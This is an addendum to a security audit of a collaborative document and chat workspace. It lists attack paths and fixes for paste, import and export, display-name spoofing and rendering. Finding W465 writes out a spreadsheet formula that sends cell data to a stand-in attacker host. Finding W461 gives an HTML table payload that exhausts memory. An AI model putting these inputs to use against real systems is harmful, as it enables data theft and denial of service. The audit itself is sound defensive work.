# AMBRE -- SECURITY AUDIT: THE WORKSPACE PRE-AUDIT OF THE INPUT SURFACES

> An addendum to [`security-preaudit-workspace-2026-11-30-consolidated.md`](security-preaudit-workspace-2026-11-30-consolidated.md),
> whose identifiers it continues from `W461`.

This addendum holds a third pass of the MVP Story "A security pre-audit of the workspace outside
the call path". Its scope is the section "Coverage left" of the consolidated report: the surfaces
that read foreign bytes or bytes a peer writes. It is an audit alone: it fixes nothing and ticks no
box.

Tree: `ccr-cd7c4606-wmq4hy` at `f95c5cb`, read on 2026-12-01. Nothing was built, run or modified.
Every finding comes from a read of the code, and none was executed. Where a step rests on code
this pass did not read, the entry says so. The author of this addendum read again the code of each
high and each medium finding.

The pass runs in seven steps, in the order of the brief. A finding that an earlier pass lists is
cited by its identifier in one line, and is not reported again.

## Summary

Counted on 2026-12-01, from the sections below.

The findings run from `W461` to `W481`. No finding is high. No finding breaks a seal, a
signature or the zero-knowledge boundary. The medium findings fall in three groups:

- **A foreign file or a paste sizes a write.** A pasted table (`W461`) and an imported file
  (`W466`, `W467`) each write without a bound, and the commit reaches every member.
- **A peer sizes the work of an honest member.** An export walk (`W462`), an export grid (`W464`),
  the attachments of a message (`W474`) and a path on the canvas (`W480`) each cost what a writer
  chooses.
- **A peer passes for another member.** A display name takes any character (`W473`).

The second group has the cause of the story "A document state a peer writes is read within
budget, held by fuzzing" of the consolidated report.

| Step | High | Medium | Low | Info |
| :-- | :-- | :-- | :-- | :-- |
| 1. Prose | 0 | 2 | 0 | 1 |
| 2. Trame | 0 | 1 | 1 | 0 |
| 3. Toile | 0 | 2 | 4 | 1 |
| 4. Murmure UI | 0 | 2 | 4 | 1 |
| 5. Bus and gated handlers | 0 | 0 | 0 | 0 |
| 6. Residency, canvas and drawing | 0 | 1 | 0 | 0 |
| 7. Content security policy | 0 | 0 | 0 | 1 |
| **Total** | **0** | **8** | **9** | **4** |

## Step 1: Prose

**Read:** `ambre-prose/src/logic/clipboard/html_paste.rs` (whole, a test module),
`table_paste.rs` (43 to 220); `ambre-convert/src/engine/prose/html_read.rs` (by search, then 780 to
1040 and 1120 to 1170), `html_write.rs` (261 to 510), `md_write.rs` (60 to 520), `md_read.rs` and
`html_doc.rs` (by search); `ambre-convert/src/engine/html.rs` (by search);
`ambre-prose/src/logic/interop.rs` (720 to 870, by search elsewhere), `docfile.rs` (whole),
`conversion.rs` (170 to 230), `tables.rs` (317 to 352); `ambre-app/src/host/pipe.rs` (255 to 290).

### W461 -- medium -- A pasted HTML table of empty rows mints 64 cells for each four bytes

- **Where:** `crates/ambre-app/src/host/pipe.rs:272-275` (the HTML half, with no size bound);
  `crates/ambre-prose/src/logic/conversion.rs:182-204` (a foreign paste goes to the converter);
  `crates/ambre-convert/src/engine/prose/html_read.rs:337-341` (`COLUMNS_MAX`, `ROWSPAN_MAX`),
  `:793-796` (each `tr` opens a row, cells or not), `:969-1036` (`layout`);
  `crates/ambre-prose/src/logic/clipboard/table_paste.rs:175-217` (`place_table`);
  `crates/ambre-prose/src/logic/tables.rs:317-352` (`mint_table`, one row per row, no cap).
- **Rule:** no row found that bounds the rows of a pasted table.
- **Path:**
  1. A page of another origin handles `copy` and sets `text/html` to
     `<table><tr><td colspan=64 rowspan=0>x` followed by N copies of `<tr>`.
  2. The user pastes into a Prose document. The listener reads the HTML whole.
  3. `layout` covers every row below the first cell, 64 slots wide, so each empty row becomes 64
     slots. The width cap holds, and the row count has no cap.
  4. `place_table` calls `mint_table` with N rows and 64 columns. Each row mints one tree node per
     column on the Logic thread, then the commit reaches every member.
- **Premise:** a browser hands the `text/html` of another page to the paste event. That is the
  normal behaviour of a copy and a paste, and it is not verified here.
- **Not read:** the cost of `mint_row` and of `write_region` per cell; the size of the delta that
  the sync layer sends for one commit.
- **Impact:** 1 MB of HTML asks for about 16 million cells. The Logic thread stalls or runs out of
  memory. If the commit lands, the document grows for every member, and each open pays the cost.
- **Fix:** cap the rows of a pasted table, and the cells of one paste, before `mint_table`. Cap the
  bytes of the HTML half at the host.

### W462 -- medium -- The export walk of Prose recurses once per nested list item or cell

- **Where:** `crates/ambre-prose/src/logic/interop/apply/walk.rs:325-338` (`walk_children`), `:340`
  (`walk_block`), `:367-371` (a list item walks its children), `:376-393` (a cell walks its
  blocks); `crates/ambre-convert/src/engine/prose/md_write.rs:72-77` (`Indent::under`),
  `:167-230` (`item`, recursive).
- **Rule:** `PROSE-140` (`INV`, `verified`): "A walk of the block tree MUST hold a bounded depth of
  the call stack, whatever depth a peer gave the tree." Its tests hold the layout, the word count
  and the cell lookup. No test holds the export walk.
- **Path:**
  1. Mallory, a writer, sends signed deltas that nest D list items, each the child of the one
     before. A table nested in a cell D times takes the same path.
  2. An honest member exports the document to Markdown, HTML, Word or ODT.
  3. `walk_roots` takes one top-level block. `walk_block` and `walk_children` call each other once
     per level, on the Logic thread.
  4. For Markdown, `item` recurses again per level, and each level copies an indent one marker
     longer. The indents cost D squared bytes.
- **Not read:** the stack size of the Logic worker in the browser; the writers of Word and ODT,
  which take the same form.
- **Impact:** at a depth of some tens of thousands, the stack of the Logic worker overflows and
  the worker traps. The export of that document fails for every member, and the trap ends the work
  that the worker held.
- **Fix:** walk the tree with an explicit stack, as the layout does, or refuse past a nesting
  depth and report the loss. Add the export walk to the tests of `PROSE-140`.

### W463 -- info -- A plaintext `.ambre` file carries the whole history of the document

- **Where:** `crates/ambre-prose/src/logic/docfile.rs:14-27` (`ExportMode::Snapshot`);
  `specs/1-Foundations/ambre-spec-docfile.md:102`.
- **Fact:** the plaintext file holds the Loro snapshot, with its history. A user who mails the
  file also sends every text that a member deleted, and the PeerID of each change. The threat table
  of the spec says "every value of the document". A reader takes that for the current values.
- **Fix:** state in the spec and in the save dialog that the file holds the history. Offer a
  shallow snapshot for a file that leaves the device.

### Checked and found sound

- **HTML export:** each text and attribute value is escaped and each control character dropped
  (`html_write.rs:488-502`). A link is written only when its scheme opens (`:333-337`). A picture is a
  `data:` address of a type the writer names (`:271-277`).
- **Markdown export:** each syntax character of a text is escaped (`md_write.rs:454-466`), a line
  that opens a block is escaped (`:470-479`), and a link target cannot end its destination
  (`:437-450`). A link that could run code is written as its text (`:358-364`).
- **HTML paste:** the tree has a nesting cap of 128 (`engine/html.rs:42`). A `script`, a `style`, a
  handler and a hidden element leave only their text. A pasted link passes the scheme list
  (`html_read.rs:1126-1131`).
- **Imported links:** a Markdown or HTML import stores any target, and the click and the print
  check the scheme before they open it (`ambre-prose/src/ui/input/dispatch.rs:487`, `logic/print.rs:231`).
- **Markdown import:** list nesting is capped at 16 (`md_read.rs:34`); raw HTML and pictures are
  dropped and reported.
- **Native file:** `docfile.rs` reads the header through `read_ambre_plaintext_as` and imports
  through the snapshot path of the schema.

## Step 2: Trame

**Read:** `ambre-trame/src/logic/clipboard.rs` (25 to 199), `interop.rs` (307 to 330, 445 to
585), `xlsx.rs` (33 to 90, 985 to 1068), `print.rs` (150 to 195, 400 to 470), `cells.rs` (20 to 95,
205 to 230); `model/axis.rs` (226 to 420), `model/sheet_index.rs` (by search), `model/line.rs`
(whole); `ambre-core/src/index.rs` (551 to 600).

Trame has no paste of HTML. A paste reads the private payload (`W412`) or the plain text (`W414`).
The CSV export that a desktop spreadsheet runs is `W439`.

### W464 -- medium -- One far cell sizes the dense grid of a CSV export and the pages of a PDF export

- **Where:** `crates/ambre-trame/src/logic/interop.rs:527-548` (`used_extent`), `:466-526`
  (`csv_write_request`, one string per cell of the rectangle); `crates/ambre-trame/src/logic/print.rs:411-422`
  (`print_extent`, which also takes each style and merge key), `:150-191` (`paginate`);
  `crates/ambre-trame/src/logic/document/axis/axes.rs:321-380` (`build`, no cap on the count of lines).
- **Rule:** no row found that bounds the cells of an export.
- **Path:**
  1. Mallory, a writer, appends R row elements and C column elements to the line lists of a sheet.
     The bytes grow as R plus C. Mallory writes one value, or one style, at the last row and the
     last column.
  2. An honest member exports the sheet to CSV. `used_extent` answers that corner, and
     `csv_write_request` builds R times C strings in one call on the Logic thread, then formats
     each one.
  3. A PDF export of the same sheet cuts R times C cells into pages. The slices are paced, but the
     recorder keeps every page until the converter writes the file.
- **Not read:** whether a later stage of the index caps the lines at `TOTAL_ROWS` (100 000) and
  `TOTAL_COLS` (1 000); the size of an empty recorded page. With those caps, the CSV rectangle
  still holds 100 million strings.
- **Impact:** the Logic thread stalls or runs out of memory on an export of a sheet that shows one
  value.
- **Fix:** write a CSV row by row from the cells that hold a value, in slices. Cap the cells and
  the pages of one export, and report the cut.

### W465 -- low -- The XLSX export writes any Excel formula that a peer stores behind the verbatim marker

- **Where:** `crates/ambre-trame/src/logic/xlsx.rs:33` (`VERBATIM_MARKER` is `\0`), `:61-65`
  (`verbatim_formula`), `:998-1005` (the export writes it "byte for byte");
  `crates/ambre-trame/src/logic/cells.rs:39-45` (the cell shows the text without the marker).
- **Rule:** `TRAME-IO-011` keeps a formula that an import could not run. No row states who may
  write the marker.
- **Path:** Mallory writes a cell whose stored text is the marker, then
  `=WEBSERVICE("https://attacker.example/?"&A1)`. Trame shows that text as a value and runs
  nothing. An honest member exports the workbook to XLSX and opens the file in a desktop
  spreadsheet, which runs the formula once editing is enabled.
- **Not read:** the formula checks of `ambre-xlsx`, beyond its length cap
  (`crates/ambre-xlsx/src/formula/text.rs:22`).
- **Impact:** the desktop spreadsheet of the victim sends the cells of the sheet to an address of
  the attacker, behind the prompts of that program. `W439` is the CSV form of the same class.
- **Fix:** keep the verbatim marker only on cells that the import wrote, for example in a register
  that the import signs. Refuse, at the export, a function that reaches the network.

### Checked and found sound

- **Text paste:** each field becomes a cell; the count of cells grows with the bytes
  (`clipboard.rs:80-112`). `materialize` refuses a cell past 10 000 lines beyond the high-water mark
  (`cells.rs:205-215`). `Pos` plus `Len` saturates (`ambre-core/src/index.rs:551-557`).
- **CSV file name:** the sheet name is cleaned and bounded (`interop.rs:504-511`).
- **Hiding registers:** a register that does not parse is refused whole (`axis.rs:238-244`); a
  duplicate line identifier is shown once (`axis.rs:333-357`).
- **XLSX widths and heights:** a key that names no line is skipped (`xlsx.rs:1028-1066`).

## Step 3: Toile

One reader read this step. The author of this addendum read again the code of W466 and W467.

**Read:** `ambre-toile/src/logic/state/import.rs` (production part), `file_jobs.rs` (1 to 272);
`logic/interop/board_import.rs`, `deck_import.rs`, `limits.rs`, `media.rs`, `mod.rs`,
`pdf_export.rs`, `png_export.rs`, `pptx_export.rs`, `raster.rs`, `svg_export.rs`, `svg_import.rs`,
less their test modules. By search: `state/groups.rs:807`, `state/caches.rs:214-216`,
`state/export.rs`, `ambre-convert/src/engine/board.rs`, `ambre-pptx/src/read/odp.rs`.

Already known and met again: `W445` (stroke and corner widths with no bound), `W442` (text and
notes taken from the file).

### W466 -- medium -- An imported file adds any count of connectors

- **Where:** `crates/ambre-toile/src/logic/interop/board_import.rs:443-479` (`links`, one connector
  per link of the file); `crates/ambre-toile/src/logic/interop/deck_import.rs:371-389` (an attached
  connector skips `check_element_count`); `crates/ambre-toile/src/logic/state/import.rs:205-238`
  (the job counts the connectors as units and caps none); `:502-507` (`finish_running_import`
  runs the rest of a job whole).
- **Rule:** `Limits::max_elements` (10 000) counts the creates alone.
- **Path:**
  1. A sender gives the victim a board file of Figma or Miro, a PPTX or an ODP. It holds two
     shapes and a million connectors between them.
  2. Each link that names two known ends becomes an `ImportConnector`, then a connector in the
     document. The slices keep each call short.
  3. Any edit of the victim, or a second import, runs the rest of the job whole on the Logic
     thread. The commit reaches every member.
- **Premise:** the board reader of the converter caps the depth of the file, not its count of
  links (`ambre-convert/src/engine/board.rs:97`, `:424`, by search).
- **Not read:** the size cap of an input file; `create_connector_inner`; the count of items the
  PPTX reader takes.
- **Impact:** the Logic thread stalls, and the document grows for every member.
- **Fix:** count each connector against the element cap, in each reader and in the job.

### W467 -- medium -- An import rebuilds every group once per group and once per frame

- **Where:** `crates/ambre-toile/src/logic/state/import.rs:735-740` (`recompute_groups` after each
  group), `:782-786` (after each frame with members); `crates/ambre-toile/src/logic/state/groups.rs:807-812`
  (`walk_elements`, a deep copy of the elements map).
- **Rule:** no row found that bounds the cost of an import slice.
- **Path:** a file holds 5 000 groups of two members, within the cap of 10 000 elements. Each group
  built copies the whole elements map, text bodies included, and walks every group. A slice of 64
  units makes 64 copies; the whole pace makes 5 000.
- **Not read:** the cost of `recompute_groups` past its first read; `append_slides_inner`, which
  reads the slide order again for each frame of a deck.
- **Impact:** an import costs the groups times the elements on the Logic thread. The same file
  stalls each member that replays the import, if the replay takes the same path.
- **Fix:** seed the bounds of the one new group, and recompute every group once, after the last
  group and the last frame.

### W468 -- low -- The pictures of one import share no decode budget, on the Logic thread

- **Where:** `crates/ambre-toile/src/logic/interop/raster.rs:95-165`; `svg_import.rs:253-258`;
  `deck_import.rs:312-331` (a picture is shared on equal bytes alone).
- **Path:** an SVG or a deck holds N different PNG files of 8192 by 8192 pixels, each a few
  hundred kilobytes. Each one is inflated to about 268 MB, copied, resized and encoded again in
  one call that is not sliced.
- **Not read:** the size cap of an input file.
- **Fix:** a budget of decoded pixels per import, and a decode per slice.

### W469 -- low -- An export embeds the stored thumbnail bytes that the board never showed

- **Where:** `crates/ambre-toile/src/logic/interop/svg_export.rs:200-213`; `pptx_export.rs:430-441`;
  `crates/ambre-toile/src/logic/state/export.rs:52-70`, `:189-196` (by search).
- **Path:** a writer stores any bytes as the thumbnail of a picture. The board refuses them past
  256 pixels or when they do not decode (`raster.rs:211-239`), and shows a placeholder. The SVG
  export embeds the same bytes as `data:image/png`, and the PPTX export packs them as a picture.
- **Impact:** the file of the victim carries a picture, or bytes for the picture parser of an
  office suite, that the victim never saw. Each picture element also copies the whole media map,
  so the export is quadratic in the pictures.
- **Fix:** export the thumbnail that the board decoded, encoded again.

### W470 -- low -- The deck import takes a rotation that is not finite

- **Where:** `crates/ambre-toile/src/logic/interop/deck_import.rs:170-181` (a compare with zero
  alone); `crates/ambre-toile/src/logic/state/import.rs:703-706`. The board import checks it
  (`board_import.rs:427-431`).
- **Premise:** the ODP reader takes the angle from `atan2` of the transform terms
  (`ambre-pptx/src/read/odp.rs:1432-1439`, by search). Whether its parser takes `NaN` was not read.
- **Fix:** refuse a rotation that is not finite, as the board import does.

### W471 -- low -- The media cache evicts no entry that is still loading

- **Where:** `crates/ambre-toile/src/logic/interop/media.rs:209-227`; `:192-197` (`touch` walks the
  list).
- **Path:** a board names many different picture hashes. The entries that load pile up past the
  capacity, and the cache counts entries, not bytes.
- **Not read:** the callers of `MediaCache`.
- **Fix:** cap the loading entries, and count the cache in bytes.

### W472 -- info -- A JPEG keeps its metadata, the place of the photograph included

- **Where:** `crates/ambre-toile/src/logic/interop/raster.rs:84-90`, `:158-164`;
  `pdf_export.rs:565-593`.
- **Fact:** an inserted JPEG is stored as it came, with its EXIF block, and a PDF export embeds it
  the same way. The members of the board, and each reader of the file, read the GPS place that the
  camera wrote.
- **Fix:** drop the metadata blocks of a picture at insert.

### Checked and found sound

- **Coordinates:** a value that is not finite becomes zero, and a clamped rectangle never inverts
  (`limits.rs:78-99`).
- **Depth and count:** the converters and the walk of Toile check the depth
  (`svg_import.rs:80-84`, `board_import.rs:61-65`). Each create calls `check_element_count`
  (`svg_import.rs:117`, `board_import.rs:415`, `deck_import.rs:154`).
- **Pictures:** the size is read from the header before the decode (`raster.rs:106-128`), and a
  thumbnail is bounded to 256 pixels (`:211-239`).
- **PNG export:** the region must be finite and positive, and the pixel count is clamped before
  the cast (`png_export.rs:62-91`).
- **SVG export:** each attribute is a number or a fixed colour, and the one address is a
  `data:image/png` of the export. No script, no `foreignObject` and no address of a user was found.
- **Links:** no hyperlink, URI action or external relation was found in the PDF, PPTX and SVG
  exports.
- **Import job:** `ImportJob::step` subtracts with `checked_sub`, and each phase reads with `get`
  (`import.rs:217-238`).

## Step 4: the Murmure UI

One reader read this step by search and by ranges. The author of this addendum read again the code
of W473 and W474.

**Read:** `ambre-murmure/src/ui/view/state.rs` (555 to 600, 726 to 771, 1415 to 1480, 2058 to 2071, 2310 to
2345, 2630 to 2705), `list.rs` (240 to 320, 460 to 700, 860 to 935), `sidebar.rs` (260 to 380),
`composer.rs` (132 to 159, 400 to 480, 850 to 900, 1080 to 1125), `mention_list.rs` (production
part), `paint.rs` (225 to 310, 636 to 700, 892 to 1075), `chrome/mod.rs` (805 to 845, 1155 to 1175,
1325 to 1345, 2420 to 2480). By search: `ambre-core/src/name.rs`, `logic/attachment.rs`,
`logic/style.rs`, `message/mod.rs`.

Already known and met again: `W426` (a reaction key, on the reaction chips at `list.rs:584`).

### W473 -- medium -- A display name takes any character, and passes for another member or for a message

- **Where:** `crates/ambre-core/src/name.rs:18-20` (`name_fits`, a length alone), `:95-107`
  (`DisplayName::admit`, a trim alone); `crates/ambre-murmure/src/ui/paint/painter.rs:1035-1069` (the header,
  shaped to the full width); `crates/ambre-murmure/src/ui/list/messages.rs:477-494` (the author and the
  notice of a new member); `crates/ambre-murmure/src/ui/composer/state.rs:132-159` (the line that says who
  types).
- **Rule:** no row found that refuses a control, a bidirectional override or a line break in a
  name. `ambre_core::attributed_label`, a name with its handle, exists, and no path of the Murmure
  UI calls it.
- **Path:**
  1. Mallory, a member, sets the display name `Alice`, or `Alice` then a line break then a text.
     A right-to-left override (U+202E) and a zero-width space (U+200B) also pass.
  2. Each message of Mallory opens with a header that reads `Alice`. The line break wraps the
     header into lines in bold that read as the start of a message.
  3. The notice "joined the conversation" and the line of who types show the same text.
- **Not read:** who signs the display name of a member (`logic/members.rs`), and whether that layer
  filters the name.
- **Impact:** in an end-to-end encrypted channel, a member speaks as another member, or as a text
  the UI seems to write. The key of the sender is the guarantee, and the UI does not show it.
- **Fix:** refuse controls, line breaks, bidirectional controls and zero-width characters in a
  display name. Show the handle beside a name that two members share.

### W474 -- medium -- One message with many picture attachments makes each viewer fetch and decode them all

- **Where:** `crates/ambre-murmure/src/ui/paint/painter.rs:955-966` (`draw_previews` records each preview
  of the row, with no clip to the window); `crates/ambre-murmure/src/ui/view/state.rs:732-746`
  (`show_pictures`, one `ShowPicture` per new picture); `crates/ambre-murmure/src/logic/attachment.rs:54-79`
  (`read` takes every entry of the list, and the name with no bound).
- **Rule:** no row found that bounds the attachments of one message on the read side.
- **Path:**
  1. Mallory sends one message with N attachments of type `image/*`, each with a valid content
     hash.
  2. Once a part of that row is on screen, the paint asks for all N pictures. The Logic and Sync
     threads fetch, open and decode each one.
  3. Each picture stays wanted, because each paint records it again.
- **Not read:** the cap of attachments on the write side; the eviction of `ui/pictures.rs`; the
  decode budget.
- **Impact:** each member who scrolls past the message pays N fetches and N decodes, and holds the
  N pictures. The row is N previews tall.
- **Fix:** cap the attachments a message reads, and ask only for the previews in the window.

### W475 -- low -- The text of a link can name another address than its target

- **Where:** `crates/ambre-murmure/src/ui/paint/painter.rs:641-669`.
- **Path:** a message holds a link whose text is `https://bank.example` and whose target is
  `https://attacker.example`. A click opens the target. The UI never shows the target.
- **Fix:** show the target of a link before it opens, or when its text reads as another address.

### W476 -- low -- The mention lookup of a row is quadratic, on each paint

- **Where:** `crates/ambre-murmure/src/message/mod.rs:603-611` (`shown_at`, a scan of every mention
  for each character); `crates/ambre-murmure/src/ui/paint/painter.rs:263`;
  `crates/ambre-murmure/src/logic/mention.rs:41-46` (a range check, with no count cap).
- **Path:** a message holds many mentions over a long text. Each paint of its row costs the
  characters times the mentions on the UI thread.
- **Not read:** the cap on the length of a message text.
- **Fix:** sort the mentions once, and walk them with the characters.

### W477 -- low -- A member named `channel` reads as the `@channel` mention

- **Where:** `crates/ambre-murmure/src/ui/mention_list.rs:108-135`.
- **Path:** a member takes the name `channel`. The mention list then shows two `@channel` entries.
  In a body, a typed `@Alice` and a true mention look the same.
- **Fix:** give the mention of a channel and a true mention a style that a text cannot take.

### W478 -- low -- The name of a member comes from the first space that lists the member

- **Where:** `crates/ambre-murmure/src/chrome/mod.rs:1328-1339` (the first match over a `HashMap` of
  spaces).
- **Path:** if two spaces list one user under two names, the name shown depends on the order of
  the map, and a name set in one space shows in another.
- **Not read:** how `logic/members.rs` gets the names.
- **Fix:** read the name in the space of the channel.

### W479 -- info -- A body can fake the marker of an edit

- **Where:** `crates/ambre-murmure/src/ui/list/messages.rs:510-513`.
- **Fact:** the marker " (edited)" is plain text after the body, so a body that ends with it looks
  edited.
- **Fix:** draw the marker with a style that a body cannot take.

### Checked and found sound

- **Link scheme:** a link must be `http` or `https` with a host, and no space or control
  (`logic/style.rs:55-63`). The click checks it again (`paint.rs:667`). A link opens on a click
  alone, with `noopener` and `noreferrer` (`ambre-app/src/host/murmure.rs:401-411`, by search).
- **Ranges:** the ranges of a mark are read with `get` at character starts (`list.rs:645-658`). The
  query of the mention list and the copy of a selection cut at boundaries
  (`mention_list.rs:84-95`, `select.rs:120-131`).
- **Paste:** the composer takes plain text alone, and carries no mention
  (`view.rs:2063-2071`, `composer.rs:855-874`).
- **Search results:** the chrome writes them as text nodes, with no `inner_html`
  (`chrome/mod.rs:2420-2455`).
- **Preview sizes:** the aspect ratio is guarded against a size of zero (`paint.rs:921-926`).

## Step 5: the bus and the handlers behind the role gate

**Read:** `ambre-bus/src/ui.rs`, `logic.rs`, `event.rs`, `command.rs` (by search for decodes,
indexes, casts and unbounded lists, then `event.rs` 770 to 806); the account of the role gate in
scope 6 of the applications addendum.

No finding. The bodies of the four files are type definitions. The commands that the gate lets
through come from the UI thread of the same page, not from a peer. Their peer-sized parts are the
exports, which steps 1 to 3 read: `W462`, `W464`, `W465` and `W469` hold them. The role gate
itself is `W432`.

### Checked and found sound

- **Bus bodies:** no `unwrap`, `expect`, index or narrowing cast was found outside the tests.
- **Kept log row:** `KeptLog::from_row` refuses a row with bytes past the value
  (`event.rs:799-805`).

## Step 6: residency, the canvas and the drawing surface

**Read:** `ambre-logic/src/residency.rs` (production part, 1 to 191); `ambre-canvas/src/render/surface.rs`
(1 to 80, 350 to 700), `renderer.rs` (155 to 200, 880 to 980), `render/mod.rs` (375 to 400, 490 to
515); `ambre-draw/src/list.rs` (by search). The sources of `lyon` and `wgpu` are not in the
container.

### W480 -- medium -- The canvas tessellates a path of any size or value, and grows its GPU buffers with no cap

- **Where:** `crates/ambre-canvas/src/render/surface.rs:384-391` (`path_outside_clip_padded`: a
  bounding box of `NaN` is never culled), `:544-574` (`fill_path`, `stroke_path`), `:615-650`
  (`fill_mesh`, `stroke_mesh`: the whole path, not trimmed to the clip), `:652-692`
  (`build_lyon_path`: each `f64` cast to `f32` with no finite check), `:355-360` (`tolerance`);
  `crates/ambre-canvas/src/render/renderer.rs:958-967` (`push_mesh`: `len() as u32` and
  `base + i`); `crates/ambre-canvas/src/render/mod.rs:494-512` (`grow_buffer_if_needed`, no cap).
- **Rule:** the wgpu row of `ambre-spec-budgets.md section 6` caps textures and buffers at 20 MB.
  No code holds that cap for the quad buffers.
- **Path:**
  1. A path reaches `fill_path` or `stroke_path` with a coordinate past the `f32` range, a `NaN`,
     or a curve far larger than the window. `W441` and `W445` are two ways a peer writes such a
     path.
  2. The clip test lets it through: an infinite box meets the clip, and a box of `NaN` fails no
     compare.
  3. `lyon` flattens the whole curve at the tolerance of the zoom. The count of segments grows
     with the size of the curve over the tolerance.
  4. `push_mesh` appends every vertex to the frame batch. Past 4 G vertices, the `u32` base wraps
     or the add overflows. `grow_buffer_if_needed` doubles the buffer to any size.
- **Premise, not verified:** the count of segments `lyon` takes for an infinite or very long
  curve; the answer of `wgpu` to a buffer past `max_buffer_size`. The default handler of an
  uncaptured `wgpu` error panics, and no handler is set here (`render/renderer.rs:1073` scopes one
  call alone). Whether Toile refuses a coordinate that is not finite on the read side was not read.
- **Impact:** the UI thread stalls or runs out of memory on one path, or the GPU error ends the
  page. Each member who scrolls to the path pays.
- **Fix:** refuse a path with a coordinate that is not finite or past a bound, before the
  tessellation. Trim the path to the clip, cap the vertices of one frame, and cap the buffers at
  the row of the budget.

### Checked and found sound

- **Residency:** an eviction, a reread and a reopen remove the document from each table before
  they open it again (`residency.rs:8-75`). A reopen whose local copy does not open fetches the
  document again (`:90-110`).
- **Transform:** a transform whose scale is not finite or near zero splits to nothing
  (`surface.rs:18-33`).
- **Glyph raster:** a size that is not finite, or past the raster cap, is refused
  (`render/atlas.rs:662`, `:696`).
- **Malformed path:** a segment before a `MoveTo` is skipped, not passed to `lyon`
  (`surface.rs:667-688`).

## Step 7: the content security policy of the page

**Read:** `scripts/trunk_post_build.py` (1 to 60, 280 to 445); `crates/ambre-app/index.html` (by
search for the order of the meta, the scripts and the styles).

### W481 -- info -- The policy of a worker opens every connection, and `'self'` admits what the object store serves

- **Where:** `scripts/trunk_post_build.py:343-358` (`worker_policy`: no `connect-src` and no
  `default-src`), `:309-334` (`policy`: `script-src 'self'` and `worker-src 'self'`).
- **Fact:** the Sync worker holds the keys and may connect to any origin. The comment states why:
  the build does not know the origin of the object store. So the policy does not hold the
  exfiltration of a key by a script that runs in the worker. `W629` is the same gap on the side of
  the relay. Where the object store answers under the page origin (`W601`), `'self'` also admits
  the bytes a member uploads as a script or a worker source. An injection point is still needed:
  none was found.
- **Fix:** write the origin of the object store into `connect-src` at install, as the install
  writes the link key. Serve the object store under an origin of its own, as the story of `W601`
  states.

### Checked and found sound

- **Page policy:** no `unsafe-inline` and no `unsafe-eval`. `wasm-unsafe-eval` admits the compile
  of a module alone. Each inline script and style is admitted by its SHA-256 digest
  (`trunk_post_build.py:425-445`). `object-src`, `base-uri` and `form-action` are `'none'`.
- **Place of the meta:** the policy meta is the second element of the head, before every script
  and style (`index.html:12`).
- **Frames:** `frame-src` names single hosts as `https` origins, and a wildcard fails the build
  (`trunk_post_build.py:291-306`). Every answer carries `frame-ancestors 'none'` (`:337`, `:396`).
- **Workers:** every worker comes from the page origin, never from `blob:` (`:27-32`, `:327`).

## Not read

This list is the scope of the pass, less the sections above. Each item carries no verdict.

- **Prose:** the writers of Word and ODT, which take the form of `W462`; `mint_row` and
  `write_region`; `conversion.rs`, `pictures.rs`, `text.rs`, `blocks.rs`, `marks.rs`, `lists.rs`
  outside the cited ranges; all of `view/`.
- **Trame:** `formula/compile.rs`, `shift.rs`, `render.rs` and the date, lookup, statistics and
  finance functions; conditional formats, validation, names, charts and comments; `message/`,
  `render/`, `ui/` and `chrome/`; whether a later stage of the index caps the lines.
- **Toile:** the test modules of `import.rs`, `file_jobs.rs` (273 to 434) and of each interop file;
  `docfile.rs` and `showcase.rs` of `interop/`; the XML escaping of the PPTX writer of
  `ambre-pptx`; the resolver of `usvg` for an external `href`; the PDF module; whether Sync checks
  a fetched blob against its content hash; `create_element_inner` and `create_connector_inner`.
- **Murmure UI:** `ui/view.rs` outside the ranges of step 4, which leaves most of the key and
  pointer handlers; the rest of `list.rs`, `sidebar.rs`, `composer.rs`, `paint.rs` and
  `chrome/mod.rs`; `commands.rs`, `markers.rs`, `select.rs`, `emoji.rs`, `ui/pictures.rs`;
  `logic/members.rs`; the caps of the logic side on text length, mentions, matches, typing lists
  and attachments.
- **Bus and threads:** the other files of `ambre-bus`; `ambre-client-core` `locale.rs`,
  `settings.rs`, `cover.rs`; `ambre-chrome` and `ambre-commands`; `ambre-logic` `fixtures.rs`,
  `bin/` and the test modules.
- **Canvas and drawing:** `editor.rs`, `text_cache.rs`, `text_input.rs`, `view.rs` and the rest of
  `renderer.rs`, `surface.rs` and `host.rs` of `ambre-canvas`; all of `ambre-draw` but a search of
  `list.rs`, so the 40 `unwrap` and index sites of the text code still carry no verdict.
- **Third-party sources:** `lyon`, `wgpu`, `kurbo`, `usvg`, `html5ever` and `loro-internal`, its
  binary import included. None of them is in the container.
- **Left by the consolidated report and not in this brief:** the test modules of `ambre-sync` and
  `ambre-server`, and the unread ranges of `updates.rs`, `lib.rs`, `websocket.rs` and
  `channels.rs`.
- **Out of scope by the brief:** `ambre-call`, the call media of `ambre-murmure` and
  `ambre-canvas`, and `ambre-sfu`.
